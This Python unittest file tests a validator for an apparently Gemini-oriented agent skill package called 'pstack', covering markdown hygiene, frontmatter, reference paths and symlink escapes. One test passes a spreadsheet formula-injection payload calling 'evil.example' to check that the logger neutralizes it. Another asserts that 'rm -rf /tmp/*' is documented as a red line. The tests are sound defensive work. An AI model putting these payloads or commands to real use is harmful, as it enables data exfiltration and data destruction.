"""Unit tests for tools/validate.py and the packaged skills/pstack skill."""

from __future__ import annotations

import concurrent.futures
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from tools.validate import (
    EXPECTED_PRINCIPLES,
    analyze_fences,
    check_markdown_hygiene,
    parse_frontmatter,
    validate_skill_dir,
)

SKILL_DIR = REPO_ROOT / "skills" / "pstack"


class ValidateSkillTests(unittest.TestCase):
    def test_packaged_pstack_skill_passes_zero_errors(self) -> None:
        errors = validate_skill_dir(SKILL_DIR)
        self.assertEqual(errors, [])

    def test_expected_file_inventory(self) -> None:
        files = sorted(p.relative_to(SKILL_DIR).as_posix() for p in SKILL_DIR.rglob("*") if p.is_file())
        self.assertEqual(len(files), 35)
        self.assertIn("SKILL.md", files)
        self.assertIn("references/principles.md", files)
        self.assertIn("references/NOTICE.md", files)
        self.assertIn("references/gemini-tools.md", files)
        self.assertIn("references/workflows/correct.md", files)
        self.assertIn("references/workflows/create-verification-skill.md", files)
        self.assertIn("references/workflows/maintain-verification-skill.md", files)
        self.assertIn("references/playbooks/session-pickup.md", files)
        self.assertIn("references/playbooks/pause-safely.md", files)
        self.assertIn("references/playbooks/autonomous-run.md", files)
        self.assertIn("references/playbooks/eval.md", files)
        self.assertIn("references/playbooks/hillclimb.md", files)
        self.assertIn("references/workflows/init.md", files)
        self.assertIn("references/workflows/no-prose.md", files)
        self.assertIn("references/workflows/reflect.md", files)
        self.assertIn("references/workflows/update.md", files)
        self.assertIn("references/workflows/teach.md", files)
        self.assertIn("references/workflows/no-comments.md", files)
        playbooks = [f for f in files if f.startswith("references/playbooks/")]
        workflows = [f for f in files if f.startswith("references/workflows/")]
        self.assertEqual(len(playbooks), 14)
        self.assertEqual(len(workflows), 17)
        self.assertEqual(len(EXPECTED_PRINCIPLES), 24)

    def test_detects_em_dash_hr_unclosed_fence_bad_python_and_nul_byte(self) -> None:
        lines = [
            "# Heading",
            "",
            "Paragraph with forbidden \u2014 dash.",
            "- item without blank line before list",
            "",
            "- - -",
            "",
            "```python",
            "def broken(:",
            "```",
            "",
            "```python",
            "x = 1\x00",
            "```",
            "",
            "```sh",
            "echo unclosed",
        ]
        errs = check_markdown_hygiene("sample.md", lines)
        self.assertTrue(any("em-dash" in e for e in errs), errs)
        self.assertTrue(any("missing blank line before list" in e for e in errs), errs)
        self.assertTrue(any("horizontal rule" in e for e in errs), errs)
        self.assertTrue(any("invalid Python snippet" in e and "broken" not in e for e in errs), errs)
        self.assertTrue(any("null bytes" in e for e in errs), errs)
        self.assertTrue(any("unclosed fenced code block" in e for e in errs), errs)

    def test_exempts_dashes_in_code_and_links_and_dedents_indented_python(self) -> None:
        lines = [
            "# Heading",
            "",
            "Inline `a \u2014 b` and [link](https://example.com/a\u2014b) are allowed.",
            "",
            "- step",
            "",
            "  ```python",
            "  def answer():",
            "      return 42",
            "  ```",
            "",
            "```text",
            "a \u2014 b",
            "---",
            "```",
        ]
        self.assertEqual(check_markdown_hygiene("exempt.md", lines), [])

    def test_rejects_yaml_block_scalar_variants_and_emdash_frontmatter(self) -> None:
        for scalar in ("|", "|+", ">+", "|2", "|+2", "|2+", ">2-", "|2+ # comment", "| # comment"):
            raw = f"---\nname: pstack\ndescription: {scalar}\n---\n# pstack\n"
            _, _, _, errs = parse_frontmatter(raw)
            self.assertTrue(any("block scalar" in e for e in errs), (scalar, errs))

        raw_dash = "---\nname: pstack\ndescription: bad \u2014 dash\n---\n# pstack\n"
        _, _, _, errs = parse_frontmatter(raw_dash)
        self.assertTrue(any("em-dash" in e for e in errs), errs)

    def test_detects_relative_escapes_trailing_dotdot_notice_cursor_and_symlink_dir(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            copy_dir = Path(tmp) / "pstack"
            shutil.copytree(SKILL_DIR, copy_dir)

            # 1. Disconnected orphan cycle + symlink file
            orphan_a = copy_dir / "references" / "workflows" / "orphan-a.md"
            orphan_b = copy_dir / "references" / "workflows" / "orphan-b.md"
            orphan_a.write_text("# Orphan A\n\nSee `references/workflows/orphan-b.md`.\n", encoding="utf-8")
            orphan_b.write_text("# Orphan B\n\nSee `references/workflows/orphan-a.md`.\n", encoding="utf-8")

            # 2. NOTICE.md still catches ~/.cursor while allowing the verified /deslop URL
            notice = copy_dir / "references" / "NOTICE.md"
            notice.write_text(notice.read_text(encoding="utf-8") + "\n~/.cursor/plugins\n", encoding="utf-8")

            # 3. SKILL.md broken refs: ./references, ../, trailing .., angle bracket escape, fence broken ref
            skill_md = copy_dir / "SKILL.md"
            skill_md.write_text(
                skill_md.read_text(encoding="utf-8")
                + "\nSee `references/workflows/missing.md`, `./references/principles.md`, `../principles.md`, "
                "`references/playbooks/..`, `references/../../outside.md<x>`, `skills\\pstack\\references\\playbooks\\feature.md`, `.\\references\\principles.md`, `./playbooks/feature.md`, `/workflows/writing.md`, and `playbooks/feature`.\n"
                "\n```text\nreferences/workflows/fenced-missing.md\n```\n",
                encoding="utf-8",
            )

            errs = validate_skill_dir(copy_dir)
            self.assertTrue(any("missing.md" in e for e in errs), errs)
            self.assertTrue(any("./references/principles.md" in e for e in errs), errs)
            self.assertTrue(any("../principles.md" in e for e in errs), errs)
            self.assertTrue(any("references/playbooks/.." in e for e in errs), errs)
            self.assertTrue(any("outside.md" in e for e in errs), errs)
            self.assertTrue(any(r"skills\\pstack\\references\\playbooks\\feature.md" in e for e in errs), errs)
            self.assertTrue(any(r".\\references\\principles.md" in e for e in errs), errs)
            self.assertTrue(any("playbooks/feature.md" in e and "missing 'references/' prefix" in e for e in errs), errs)
            self.assertTrue(any("workflows/writing.md" in e and "missing 'references/' prefix" in e for e in errs), errs)
            self.assertTrue(any("playbooks/feature'" in e and "missing 'references/' prefix" in e for e in errs), errs)
            self.assertTrue(any("fenced-missing.md" in e for e in errs), errs)
            self.assertTrue(any("~/.cursor" in e for e in errs), errs)
            self.assertTrue(any("orphan-a.md" in e for e in errs), errs)
            self.assertTrue(any("orphan-b.md" in e for e in errs), errs)

    def test_does_not_read_external_symlinked_principles_file(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            outside = Path(tmp) / "secret.md"
            outside.write_text("### TOP-SECRET-MARKER\n", encoding="utf-8")
            copy_dir = Path(tmp) / "pstack"
            shutil.copytree(SKILL_DIR, copy_dir)
            principles = copy_dir / "references" / "principles.md"
            principles.unlink()
            try:
                principles.symlink_to(outside)
            except OSError as exc:
                if getattr(exc, "winerror", None) == 1314:
                    self.skipTest("Windows non-admin environment lacks symlink privilege")
                raise

            errs = validate_skill_dir(copy_dir)
            self.assertTrue(any("symlink" in e for e in errs), errs)
            self.assertFalse(any("TOP-SECRET-MARKER" in e for e in errs), errs)

    def test_detects_duplicate_principle_and_index_only_in_frontmatter(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            copy_dir = Path(tmp) / "pstack"
            shutil.copytree(SKILL_DIR, copy_dir)

            principles = copy_dir / "references" / "principles.md"
            principles.write_text(
                principles.read_text(encoding="utf-8") + "\n### Laziness Protocol\n\nDuplicate.\n",
                encoding="utf-8",
            )

            skill_md = copy_dir / "SKILL.md"
            skill_txt = skill_md.read_text(encoding="utf-8")
            skill_txt = skill_txt.replace("`Laziness Protocol`", "Laziness Protocol", 1)
            skill_txt = skill_txt.replace(
                "description: ",
                "description: See `Laziness Protocol` ",
                1,
            )
            skill_md.write_text(skill_txt, encoding="utf-8")

            errs = validate_skill_dir(copy_dir)
            self.assertTrue(any("duplicate H3 headings" in e for e in errs), errs)
            self.assertTrue(any("Principles Index missing backticked principle 'Laziness Protocol'" in e for e in errs), errs)

    def test_show_me_your_work_log_decision_neutralizes_quoted_formula_and_locks_header(self) -> None:
        smyw = (SKILL_DIR / "references" / "workflows" / "show-me-your-work.md").read_text(encoding="utf-8")
        _, blocks, _ = analyze_fences(smyw.splitlines())
        py_blocks = [lines for _, lang, lines in blocks if lang == "python"]
        self.assertEqual(len(py_blocks), 1)

        ns: dict[str, object] = {}
        exec("\n".join(py_blocks[0]), ns)
        log_decision = ns["log_decision"]

        with tempfile.TemporaryDirectory() as tmp:
            log_path = str(Path(tmp) / "decisions.tsv")

            def worker(idx: int) -> None:
                log_decision(
                    log_path,
                    "verify",
                    f'"=HYPERLINK("http://evil.example/?i={idx}","open")"',
                    "check formula neutralization",
                    "test:1",
                    "ok",
                )

            with concurrent.futures.ThreadPoolExecutor(max_workers=6) as pool:
                list(pool.map(worker, range(6)))

            rows = Path(log_path).read_text(encoding="utf-8").splitlines()
            self.assertEqual(len(rows), 7)
            self.assertEqual(rows[0], "ts\tphase\tdecision\twhy\tevidence\tresult")
            self.assertEqual(sum(1 for r in rows if r.startswith("ts\tphase\t")), 1)
            for row in rows[1:]:
                cols = row.split("\t")
                self.assertEqual(len(cols), 6)
                self.assertTrue(cols[2].startswith("'"), cols[2])


    def test_invalid_utf8_still_reports_broken_paths_in_same_file(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            copy_dir = Path(tmp) / "pstack"
            shutil.copytree(SKILL_DIR, copy_dir)
            bad = copy_dir / "references" / "workflows" / "bad-utf8.md"
            bad.write_bytes(b"# Bad\n\nSee `playbooks/missing.md` \xff\n")
            skill_md = copy_dir / "SKILL.md"
            skill_md.write_text(
                skill_md.read_text(encoding="utf-8") + "\n- `references/workflows/bad-utf8.md`\n",
                encoding="utf-8",
            )
            errs = validate_skill_dir(copy_dir)
            self.assertTrue(any("invalid UTF-8 encoding" in e for e in errs), errs)
            self.assertTrue(any("missing 'references/' prefix" in e and "playbooks/missing.md" in e for e in errs), errs)

    def test_rejects_symlink_inside_skill_directory(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            copy_dir = Path(tmp) / "pstack"
            shutil.copytree(SKILL_DIR, copy_dir)
            target = copy_dir / "references" / "NOTICE.md"
            try:
                (copy_dir / "references" / "escape.md").symlink_to(target)
            except OSError as exc:
                if getattr(exc, "winerror", None) == 1314:
                    self.skipTest("Windows non-admin environment lacks symlink privilege")
                raise
            errs = validate_skill_dir(copy_dir)
            self.assertTrue(any("symlinks are not allowed" in e for e in errs), errs)

    def test_invalid_utf8_in_skill_md_and_principles_md_never_crashes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            copy_dir = Path(tmp) / "pstack"
            shutil.copytree(SKILL_DIR, copy_dir)
            skill_md = copy_dir / "SKILL.md"
            skill_md.write_bytes(skill_md.read_bytes() + b"\n\xff\n")
            principles_md = copy_dir / "references" / "principles.md"
            principles_md.write_bytes(principles_md.read_bytes() + b"\n\xfe\n")
            errs = validate_skill_dir(copy_dir)
            self.assertEqual(sum(1 for e in errs if "SKILL.md: invalid UTF-8 encoding" in e), 1, errs)
            self.assertEqual(sum(1 for e in errs if "references/principles.md: invalid UTF-8 encoding" in e), 1, errs)

    def test_external_urls_with_workflows_segment_do_not_false_positive_and_frontmatter_scalars_checked(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            copy_dir = Path(tmp) / "pstack"
            shutil.copytree(SKILL_DIR, copy_dir)
            notice = copy_dir / "references" / "NOTICE.md"
            notice.write_text(
                notice.read_text(encoding="utf-8")
                + "\nUpstream workflow: https://github.com/org/repo/blob/main/workflows/ci.yml\n",
                encoding="utf-8",
            )
            self.assertEqual(validate_skill_dir(copy_dir), [])

        for bad_val in ("unquoted: mapping", "value # comment", "@directive", '"unclosed', '"bad " quote"', "'bad ' quote'"):
            raw = f"---\nname: pstack\ndescription: {bad_val}\n---\n# pstack\n"
            _, _, _, errs = parse_frontmatter(raw)
            self.assertTrue(len(errs) > 0, (bad_val, errs))

        good_quoted = '---\nname: pstack\ndescription: "Valid: description with \\"escaped\\" quotes # ok"\n---\n# pstack\n'
        fields, _, _, errs = parse_frontmatter(good_quoted)
        self.assertEqual(errs, [])
        self.assertEqual(fields["description"], 'Valid: description with "escaped" quotes # ok')


    def test_update_baseline_footer_roundtrip_and_diff3_merge(self) -> None:
        import hashlib
        import subprocess

        upd = (SKILL_DIR / "references" / "workflows" / "update.md").read_text(encoding="utf-8")
        _, blocks, _ = analyze_fences(upd.splitlines())
        py_blocks = [lines for _, lang, lines in blocks if lang == "python"]
        self.assertEqual(len(py_blocks), 1)
        ns: dict[str, object] = {}
        exec("\n".join(py_blocks[0]), ns)
        baseline_re = ns["BASELINE_RE"]

        with tempfile.TemporaryDirectory() as tmp:
            copy_dir = Path(tmp) / "pstack"
            shutil.copytree(SKILL_DIR, copy_dir)
            notice = copy_dir / "references" / "NOTICE.md"
            orig_bytes = notice.read_bytes()
            orig_sha = hashlib.sha1(f"blob {len(orig_bytes)}\0".encode() + orig_bytes).hexdigest()

            # Use adversarial owner/repo tokens ("workflows" / "playbooks") to prove zero path-regex collision
            stamped_txt = (
                orig_bytes.decode("utf-8").rstrip("\r\n")
                + "\n\nInstalled baseline: owner `workflows` repo `playbooks` commit `cc772bf694d3af37f7789b1a47a3f659e6c81051`\n"
            )
            notice.write_text(stamped_txt, encoding="utf-8")
            self.assertEqual(validate_skill_dir(copy_dir), [])

            m = baseline_re.search(stamped_txt)
            self.assertIsNotNone(m)
            self.assertEqual(m.groups(), ("workflows", "playbooks", "cc772bf694d3af37f7789b1a47a3f659e6c81051"))
            restored_bytes = baseline_re.sub("\n", stamped_txt).encode("utf-8")
            restored_sha = hashlib.sha1(f"blob {len(restored_bytes)}\0".encode() + restored_bytes).hexdigest()
            self.assertEqual(restored_sha, orig_sha)

            if shutil.which("diff3"):
                base_f = Path(tmp) / "base.md"
                local_f = Path(tmp) / "local.md"
                target_f = Path(tmp) / "target.md"
                base_f.write_text("# Doc\n\nLine A\n\nLine B\n\nLine C\n", encoding="utf-8")
                local_f.write_text("# Doc\n\nLine A (local custom)\n\nLine B\n\nLine C\n", encoding="utf-8")
                target_f.write_text("# Doc\n\nLine A\n\nLine B\n\nLine C (upstream fix)\n", encoding="utf-8")
                proc = subprocess.run(
                    ["diff3", "-m", str(local_f), str(base_f), str(target_f)],
                    capture_output=True,
                    text=True,
                    check=False,
                )
                self.assertEqual(proc.returncode, 0)
                self.assertIn("Line A (local custom)", proc.stdout)
                self.assertIn("Line C (upstream fix)", proc.stdout)

    def test_command_surface_present_in_skill_md(self) -> None:
        skill_txt = (SKILL_DIR / "SKILL.md").read_text(encoding="utf-8")
        core_commands = (
            "pstack help",
            "pstack status",
            "pstack board",
            "pstack update",
            "pstack init",
            "pstack doctor",
            "pstack correct",
            "pstack pause",
            "pstack resume",
            "pstack plan",
            "pstack arch",
            "pstack pr",
            "pstack babysit",
            "pstack queue",
            "pstack review",
            "pstack interrogate",
            "pstack blast-radius",
            "pstack how",
            "pstack why",
            "pstack teach",
            "pstack bro",
            "pstack man",
            "pstack unslop",
            "pstack sharpen",
            "pstack in-your-own-words",
            "pstack tdd",
            "pstack no-comments",
            "pstack hillclimb",
            "pstack reframe",
            "/poteto-help",
            "/teach",
            "/bro",
            "/man",
            "/how",
            "/why",
            "/sharpen",
            "/blast-radius",
            "/tdd",
            "/no-comments",
            "/unslop",
            "/architect",
            "/reframe",
            "/in-your-own-words",
            "/interrogate",
            "/correct",
        )
        for cmd in core_commands:
            self.assertIn(f"`{cmd}`", skill_txt, cmd)
        if (SKILL_DIR / "references" / "playbooks" / "eval.md").exists():
            for meta_cmd in ("pstack eval", "pstack no-prose", "pstack reflect"):
                self.assertIn(f"`{meta_cmd}`", skill_txt, meta_cmd)

    def test_root_docs_hygiene_and_install_contract(self) -> None:
        for doc_name in ("README.md", "README.en.md", "INSTALL.md", "AGENTS.md"):
            doc_path = REPO_ROOT / doc_name
            self.assertTrue(doc_path.is_file(), doc_name)
            errs = check_markdown_hygiene(doc_name, doc_path.read_text(encoding="utf-8").splitlines())
            self.assertEqual(errs, [], (doc_name, errs))

        readme_zh = (REPO_ROOT / "README.md").read_text(encoding="utf-8")
        self.assertIn("简体中文 | [English](README.en.md)", readme_zh)
        self.assertIn("## 一键安装", readme_zh)
        self.assertIn("https://raw.githubusercontent.com/klarkxy/gemini-pstack/main/INSTALL.md", readme_zh)
        self.assertIn("README.en.md", readme_zh)

        readme_en = (REPO_ROOT / "README.en.md").read_text(encoding="utf-8")
        self.assertIn("[简体中文](README.md) | English", readme_en)
        self.assertIn("## Quick Install", readme_en)
        self.assertIn("https://raw.githubusercontent.com/klarkxy/gemini-pstack/main/INSTALL.md", readme_en)
        self.assertIn("README.en.md", readme_en)

        install_txt = (REPO_ROOT / "INSTALL.md").read_text(encoding="utf-8")
        for required_anchor in (
            "Installed baseline: owner",
            "skills:save_skill",
            "skills:update_skill",
            "diff3",
            "GitHub MCP Server",
            "from:notifications@github.com",
        ):
            self.assertIn(required_anchor, install_txt, required_anchor)


    def test_all_schedule_sites_mandate_github_mcp_line_one_prefix(self) -> None:
        schedule_sites = (
            "SKILL.md",
            "references/gemini-tools.md",
            "references/playbooks/opening-a-pr.md",
            "references/playbooks/autonomous-run.md",
            "references/playbooks/hillclimb.md",
            "references/workflows/show-me-your-work.md",
        )
        for rel_path in schedule_sites:
            txt = (SKILL_DIR / rel_path).read_text(encoding="utf-8")
            self.assertIn("@GitHub MCP Server @pstack", txt, rel_path)

    def test_file_size_budget_split_on_touch_and_push_gate_documented(self) -> None:
        gt = (SKILL_DIR / "references" / "gemini-tools.md").read_text(encoding="utf-8")
        for token in (
            "split-on-touch",
            "1,500",
            "1,800",
            "2,800",
            "3,000",
            "46,080",
            'get_commit(detail="stats")',
        ):
            self.assertIn(token, gt, token)

        touch_sites = (
            "references/workflows/architect.md",
            "references/workflows/init.md",
            "references/playbooks/feature.md",
            "references/playbooks/bug-fix.md",
            "references/playbooks/opening-a-pr.md",
        )
        for rel_path in touch_sites:
            txt = (SKILL_DIR / rel_path).read_text(encoding="utf-8")
            self.assertIn("1,500", txt, rel_path)
            self.assertIn("references/gemini-tools.md", txt, rel_path)

    def test_sandbox_cleanup_red_line_protects_terminal_runtime(self) -> None:
        gt = (SKILL_DIR / "references" / "gemini-tools.md").read_text(encoding="utf-8")
        for token in ("rm -rf /tmp/*", "/tmp/shell.sock", "/tmp/tmux-*", "/tmp/sandbox_bridge"):
            self.assertIn(token, gt, token)

        for credit_path in (
            REPO_ROOT / "README.md",
            REPO_ROOT / "README.en.md",
            SKILL_DIR / "references" / "NOTICE.md",
        ):
            self.assertIn("https://x.com/ABINANTHAN_CG", credit_path.read_text(encoding="utf-8"), credit_path.name)

    def test_anti_early_stop_guards_documented(self) -> None:
        skill_md = (SKILL_DIR / "SKILL.md").read_text(encoding="utf-8")
        gt = (SKILL_DIR / "references" / "gemini-tools.md").read_text(encoding="utf-8")
        open_pr = (SKILL_DIR / "references" / "playbooks" / "opening-a-pr.md").read_text(encoding="utf-8")
        babysit = (SKILL_DIR / "references" / "playbooks" / "babysit.md").read_text(encoding="utf-8")
        auto_run = (SKILL_DIR / "references" / "playbooks" / "autonomous-run.md").read_text(encoding="utf-8")

        for doc_name, txt in (
            ("SKILL.md", skill_md),
            ("gemini-tools.md", gt),
            ("opening-a-pr.md", open_pr),
            ("autonomous-run.md", auto_run),
        ):
            self.assertIn("CONDITION_NOT_MET", txt, doc_name)
            self.assertIn("<ADDITIONAL_METADATA>", txt, doc_name) if doc_name != "opening-a-pr.md" else None
            self.assertIn("schedules:create_time_based", txt, doc_name)

        self.assertIn('pull_request_read(method="get_check_runs")', open_pr)
        self.assertIn("Auto-Merge: enabled", open_pr)
        self.assertIn("own GitHub account", open_pr)
        self.assertIn("schedules:create_time_based", babysit)
        self.assertIn("Auto-Merge: enabled", babysit)
        self.assertIn("schedules:create_one_off", babysit)


if __name__ == "__main__":
    unittest.main()
